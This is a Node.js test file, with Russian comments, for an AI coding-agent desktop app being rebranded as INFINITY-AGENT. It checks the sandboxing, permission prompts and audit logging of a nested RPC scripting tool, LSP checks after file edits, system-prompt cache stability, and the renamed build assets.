  fs.writeFileSync(path.join(ws, 'sub', 'probe.py'), [
    'import os, sys',
    'from ferst_rpc import call',
    'print(call("calc", {"expression": sys.argv[1]}))',
    'print("cwd=" + os.path.basename(os.getcwd()))',
    'print("arg2=" + (sys.argv[2] if len(sys.argv) > 2 else ""))',
  ].join('\n'), 'utf8');
  const outScript = await registry.execute('run_rpc_script', JSON.stringify({ script: 'sub/probe.py', args: ['2+3', 'hello rpc'], cwd: 'sub' }), { session, toolCallId: 'rpc-2' });
  assert.equal(outScript.ok, true, outScript.error || outScript.result);
  assert.match(outScript.result, /2\+3 = 5/);
  assert.match(outScript.result, /cwd=sub/);
  assert.match(outScript.result, /arg2=hello rpc/);

  // Защита от выхода за рабочую папку и рекурсивного run_rpc_script
  const escape = await registry.execute('run_rpc_script', JSON.stringify({ script: '../outside.py' }), { session });
  assert.equal(escape.ok, false);
  assert.match(escape.error, /вне рабочей папки/);
  const recurse = await registry.execute('run_rpc_script', JSON.stringify({ code: 'from ferst_rpc import try_call\nprint(try_call("run_rpc_script", {"code": "print(1)"}).get("denied"))' }), { session, toolCallId: 'rpc-3' });
  assert.equal(recurse.ok, true, recurse.error || recurse.result);
  assert.match(recurse.result, /True/);

  // Лимит вложенных вызовов
  const limitCode = 'from ferst_rpc import try_call\nfor i in range(4):\n    print(try_call("calc", {"expression": f"{i}+1"}).get("ok"))';
  const outLimit = await registry.execute('run_rpc_script', JSON.stringify({ code: limitCode, max_calls: 2 }), { session, toolCallId: 'rpc-4' });
  assert.equal(outLimit.ok, true, outLimit.error || outLimit.result);
  assert.match(outLimit.result, /True\r?\nTrue\r?\nFalse\r?\nFalse/);

  // Режим ask: подтверждения для внешнего и вложенного рискованного инструмента
  settings.permissions.mode = 'ask';
  const asked = [];
  const confirmAllow = async (p) => { asked.push(p.tool); return { decision: 'allow' }; };
  const risky = 'from ferst_rpc import call\nprint(call("run_command", {"command": "echo rpc-nested-ok"}))';
  const outAsk = await registry.execute('run_rpc_script', JSON.stringify({ code: risky }), { session, confirm: confirmAllow, toolCallId: 'rpc-5' });
  assert.equal(outAsk.ok, true, outAsk.error || outAsk.result);
  assert.deepEqual(asked, ['run_rpc_script', 'run_command']);
  assert.match(outAsk.result, /rpc-nested-ok/);
  const outDeny = await registry.execute('run_rpc_script', JSON.stringify({ code: risky }), {
    session, toolCallId: 'rpc-6',
    confirm: async (p) => ({ decision: p.tool === 'run_rpc_script' ? 'allow' : 'deny' }),
  });
  assert.equal(outDeny.ok, true, outDeny.error || outDeny.result);
  assert.match(outDeny.result, /exit_code: 1/);
  assert.match(outDeny.result, /ОТКАЗ ПОЛЬЗОВАТЕЛЯ/);
  const unattended = await registry.execute('run_rpc_script', JSON.stringify({ code: 'print(1)' }), { session });
  assert.equal(unattended.ok, false);
  assert.equal(unattended.denied, true);
  assert.match(unattended.error, /требует подтверждения/);
  settings.permissions.mode = 'readonly';
  const ro = await registry.execute('run_rpc_script', JSON.stringify({ code: 'print(1)' }), { session, confirm: confirmAllow });
  assert.equal(ro.ok, false);
  assert.match(ro.error, /Только чтение|только чтение/);

  await audit.flush();
  const entries = await audit.tail(200);
  assert.ok(entries.some((e) => e.tool === 'run_rpc_script' && e.ok === true));
  assert.ok(entries.some((e) => e.tool === 'read_file' && e.ok === true), 'вложенный read_file пишется в аудит');
  assert.ok(entries.some((e) => e.tool === 'calc' && e.ok === true), 'вложенный calc пишется в аудит');
  assert.ok(entries.some((e) => e.tool === 'write_file' && e.ok === true), 'вложенный write_file пишется в аудит');
  assert.ok(entries.some((e) => e.tool === 'run_command' && e.decision === 'approved' && e.ok === true), 'вложенный run_command подтверждается и пишется в аудит');
  assert.ok(entries.some((e) => e.tool === 'run_command' && e.decision === 'denied' && e.ok === false), 'отказ вложенному run_command пишется в аудит');

  // На уровне цикла агента: один внешний tool-call, вложенные вызовы не создают шагов модели и не попадают в messages
  settings.permissions.mode = 'auto';
  const engineCalls = [];
  const responses = [
    {
      content: '', reasoning: '', usage: makeUsage(10, 3), finish_reason: 'tool_calls', timing: {},
      tool_calls: [{
        id: 'rpc_agent_1', type: 'function',
        function: { name: 'run_rpc_script', arguments: JSON.stringify({ code: 'from ferst_rpc import call\nsecret = call("read_file", {"path": "secret.txt"})\nprint("done", len(secret))' }) },
      }],
    },
    { content: 'Готово: RPC-скрипт выполнен.', reasoning: '', tool_calls: [], usage: makeUsage(12, 4), finish_reason: 'stop', timing: {} },
  ];
  const engine = { model: 'mock-model', contextLength: 100000, async chat(opts) { engineCalls.push(opts); return responses.shift(); } };
  const agent = new Agent({ engine, registry, memory: null });
  const rpcSession = { id: 'sess-rpc-agent', title: 'rpc', messages: [], workspace: ws };
  const final = await agent.run({ session: rpcSession, userMessage: 'запусти rpc', onEvent: () => {} });
  assert.equal(final, 'Готово: RPC-скрипт выполнен.');
  assert.equal(engineCalls.length, 2, 'модель вызывается один раз до скрипта и один раз после — без шага на каждый вложенный tool-call');
  const toolMsgs = engineCalls[1].messages.filter((m) => m.role === 'tool');
  assert.equal(toolMsgs.length, 1, 'в контексте только один внешний tool-результат');
  assert.ok(toolMsgs[0].content.includes('done'));
  assert.ok(!toolMsgs[0].content.includes('UNIQUE_INNER_CONTENT_ABC123'), 'содержимое вложенного read_file не попало в контекст');
});

test('tools: автопроверка LSP после write_file/edit_file возвращает ошибки сразу', async () => {
  const dir = tmp('autoverify');
  const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir, lsp: { enabled: true } };
  const permissions = new PermissionManager({ getSettings: () => settings });
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions });
  await registry.init();
  const session = { id: 'sess-verify', workspace: dir };
  const calls = [];
  registry.lsp = {
    async diagnostics(file, opts) {
      calls.push({ file, opts });
      return {
        source: 'mock-lsp',
        diagnostics: [
          { file, line: 2, column: 3, severity: 'error', message: 'Expected semicolon' },
          { file, line: 4, column: 1, severity: 'warning', message: 'unused warning' },
        ],
      };
    },
  };
  const out = await registry.execute('write_file', JSON.stringify({ path: 'lib/a.js', content: 'const a = 1\n' }), { session, toolCallId: 'verify-1' });
  assert.equal(out.ok, true, out.error || out.result);
  assert.match(out.result, /Автопроверка после правки \(mock-lsp\) — ошибок: 1/);
  assert.match(out.result, /lib\/a\.js:2:3: Expected semicolon/);
  assert.ok(!out.result.includes('unused warning'), 'предупреждения не засоряют ответ инструмента');
  assert.equal(calls.length, 1);
  assert.equal(path.resolve(calls[0].file), path.resolve(dir, 'lib', 'a.js'));
  assert.equal(path.resolve(calls[0].opts.root), path.resolve(dir));

  registry.lsp = { async diagnostics() { return { source: 'mock-lsp', diagnostics: [] }; } };
  const out2 = await registry.execute('edit_file', JSON.stringify({ path: 'lib/a.js', old_string: 'const a = 1', new_string: 'const a = 2' }), { session });
  assert.equal(out2.ok, true, out2.error || out2.result);
  assert.ok(!out2.result.includes('Автопроверка'), 'без ошибок блок не добавляется');

  let nonCodeCalls = 0;
  registry.lsp = { async diagnostics() { nonCodeCalls++; return { source: 'mock-lsp', diagnostics: [{ severity: 'error', message: 'x' }] }; } };
  const outMd = await registry.execute('write_file', JSON.stringify({ path: 'README.md', content: '# test\n' }), { session });
  assert.equal(outMd.ok, true, outMd.error || outMd.result);
  assert.equal(nonCodeCalls, 0, 'markdown не проверяется как код');

  settings.lsp.enabled = false;
  registry.lsp = { async diagnostics() { nonCodeCalls++; return { source: 'mock-lsp', diagnostics: [{ severity: 'error', message: 'x' }] }; } };
  const outOff = await registry.execute('write_file', JSON.stringify({ path: 'lib/b.js', content: 'const b = 1;\n' }), { session });
  assert.equal(outOff.ok, true, outOff.error || outOff.result);
  assert.equal(nonCodeCalls, 0, 'при выключенном LSP автопроверка не запускается');
});

test('agent: дисциплина кэша — стабильный system prompt, динамический контекст в хвосте', async () => {
  const dir = tmp('cache');
  const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir, lsp: { enabled: false } };
  const permissions = new PermissionManager({ getSettings: () => settings });
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions });
  await registry.init();
  const calls = [];
  const engine = {
    model: 'mock-cache', contextLength: 100000,
    async chat(opts) {
      calls.push(opts);
      return { content: 'ok', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  let turn = 0;
  const fakeMemory = {
    async buildAutoContext() { return { enabled: false }; },
    async searchHybrid() {
      turn++;
      return [{ kind: 'fact', subject: 'Проект', attribute: 'факт', value: 'динамическое-значение-' + turn, file: 'fact' }];
    },
  };
  const agent = new Agent({ engine, registry, memory: fakeMemory });
  const session = { id: 'sess-cache', title: 'cache', messages: [], workspace: dir };
  await agent.run({ session, userMessage: 'первый вопрос', onEvent: () => {} });
  await agent.run({ session, userMessage: 'второй вопрос', onEvent: () => {} });
  assert.equal(calls.length, 2);
  const sys0 = String(calls[0].messages[0].content);
  const sys1 = String(calls[1].messages[0].content);
  assert.equal(sys0, sys1, 'system prompt должен быть байт-в-байт стабильным между ходами');
  assert.ok(!sys0.includes('динамическое-значение'), 'динамическая память не попадает в system prompt');
  assert.ok(!sys0.includes('Текущие дата и время'), 'дата вынесена из стабильного system prompt');
  const dyn0 = calls[0].messages[calls[0].messages.length - 1];
  const dyn1 = calls[1].messages[calls[1].messages.length - 1];
  assert.equal(dyn0.role, 'user');
  assert.match(String(dyn0.content), /Служебный контекст/);
  assert.match(String(dyn0.content), /динамическое-значение-1/);
  assert.match(String(dyn1.content), /второй вопрос[\s\S]*динамическое-значение-2/);
  // История append-only: второй запрос = system + user1 + assistant1 + user2(+контекст)
  assert.equal(calls[1].messages.length, 4);
  assert.equal(calls[1].messages[1].content, 'первый вопрос');
  assert.equal(calls[1].messages[2].content, 'ok');
  assert.equal(calls[1].messages[3].role, 'user');
  // split-режим buildSystemPrompt: system не зависит от memResults, dynamic — зависит
  const p1 = agent.buildSystemPrompt([{ kind: 'fact', subject: 'X', attribute: 'a', value: 'v1', file: 'f' }], { workspace: dir }, [], [], [], '', null, '', { split: true });
  const p2 = agent.buildSystemPrompt([{ kind: 'fact', subject: 'X', attribute: 'a', value: 'v2', file: 'f' }], { workspace: dir }, [], [], [], '', null, '', { split: true });
  assert.equal(p1.system, p2.system);
  assert.match(p1.dynamic, /X · a = v1/);
  assert.match(p2.dynamic, /X · a = v2/);
  // Полный buildSystemPrompt (совместимость) по-прежнему включает динамические блоки
  const full = agent.buildSystemPrompt([{ kind: 'fact', subject: 'X', attribute: 'a', value: 'v3', file: 'f' }], { workspace: dir }, []);
  assert.match(full, /X · a = v3/);
});

test('ребрендинг: INFINITY-AGENT, логотип-бесконечность, совместимость данных FerstAgent', () => {
  const pkg = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8'));
  assert.equal(pkg.name, 'infinity-agent');
  const ebPath = [path.join(ROOT, 'electron-builder.config.js'), path.join(ROOT, '..', 'electron-builder.config.js')].find((p) => fs.existsSync(p));
  assert.ok(ebPath, 'нет electron-builder.config.js');
  const eb = fs.readFileSync(ebPath, 'utf8');
  assert.ok(eb.includes("productName: 'INFINITY-AGENT'"));
  assert.ok(eb.includes("appId: 'com.infinityagent.app'"));
  assert.ok(eb.includes("executableName: 'infinity-agent'"));
  assert.ok(eb.includes("INFINITY-AGENT-${version}-setup.${ext}"));
  assert.ok(eb.includes("INFINITY-AGENT-${version}-portable.${ext}"));
  assert.ok(eb.includes("INFINITY-AGENT-${version}-x86_64.${ext}"));
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  assert.ok(html.includes('INFINITY-AGENT'));
  assert.ok(html.includes('M18.178 8c5.096'), 'в UI должен быть SVG-знак бесконечности');
  assert.ok(!html.includes('M13 2 3 14h9l-1 8'), 'старая молния в UI не должна оставаться');
  const welcome = fs.readFileSync(path.join(ROOT, 'public', 'welcome.html'), 'utf8');
  assert.ok(welcome.includes('INFINITY-AGENT') && welcome.includes('M18.178 8c5.096'));
  const main = fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8');
  assert.ok(main.includes("app.setName('INFINITY-AGENT')"));
  assert.ok(main.includes("app.setAppUserModelId('com.infinityagent.app')"));
  assert.ok(main.includes("path.join(appData, 'FerstAgent')"), 'должна быть совместимость со старым каталогом данных');
  assert.ok(main.includes('preserveLegacyUserData'));
  const linuxMain = fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8');
  assert.ok(linuxMain.includes('realAppIconSource') && main.includes('infinity-agent.ico'));
  const secret = fs.readFileSync(path.join(ROOT, 'src', 'secret-store.js'), 'utf8');
  assert.ok(secret.includes("'INFINITY-AGENT'") && secret.includes("'FerstAgent'"), 'keychain должен поддерживать старое имя сервиса');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  assert.ok(srv.includes('/miniapp-api/sdk.js'));
  assert.ok(srv.includes("'X-Ferst-Token'"), 'технический заголовок API остаётся совместимым');
  const icon = fs.readFileSync(path.join(ROOT, 'electron', 'icon.png'));
  assert.ok(icon.length > 15000 && icon[0] === 0x89 && icon[1] === 0x50 && icon[2] === 0x4e && icon[3] === 0x47);
  const ico = fs.readFileSync(path.join(ROOT, 'electron', 'icon.ico'));
  assert.ok(ico.length > 15000 && ico[0] === 0 && ico[1] === 0 && ico[2] === 1);
  const buildIcon = [path.join(ROOT, 'build', 'icon.png'), path.join(ROOT, '..', 'build', 'icon.png')].find((p) => fs.existsSync(p));
  if (buildIcon) assert.ok(fs.readFileSync(buildIcon).equals(icon), 'иконка сборки должна совпадать с electron/icon.png');
  const mk = fs.readFileSync(path.join(ROOT, 'scripts', 'make-icons.js'), 'utf8');
  assert.ok(mk.includes('curveDistance') && mk.includes('0.5 + 0.30 * Math.cos(t)'));
  // Arch-комплект (если папка есть) тоже должен быть под новым именем
  const archDir = path.join(ROOT, 'arch');
  if (fs.existsSync(archDir)) {
    const pk = fs.readFileSync(path.join(archDir, 'PKGBUILD'), 'utf8');
    assert.ok(pk.includes('pkgname=infinity-agent') && pk.includes('INFINITY-AGENT-${pkgver}-x86_64.AppImage'));
    assert.ok(pk.includes('usr/bin/infinity-agent') && pk.includes('infinity-agent.desktop') && pk.includes('infinity-agent.png'));
  }
});
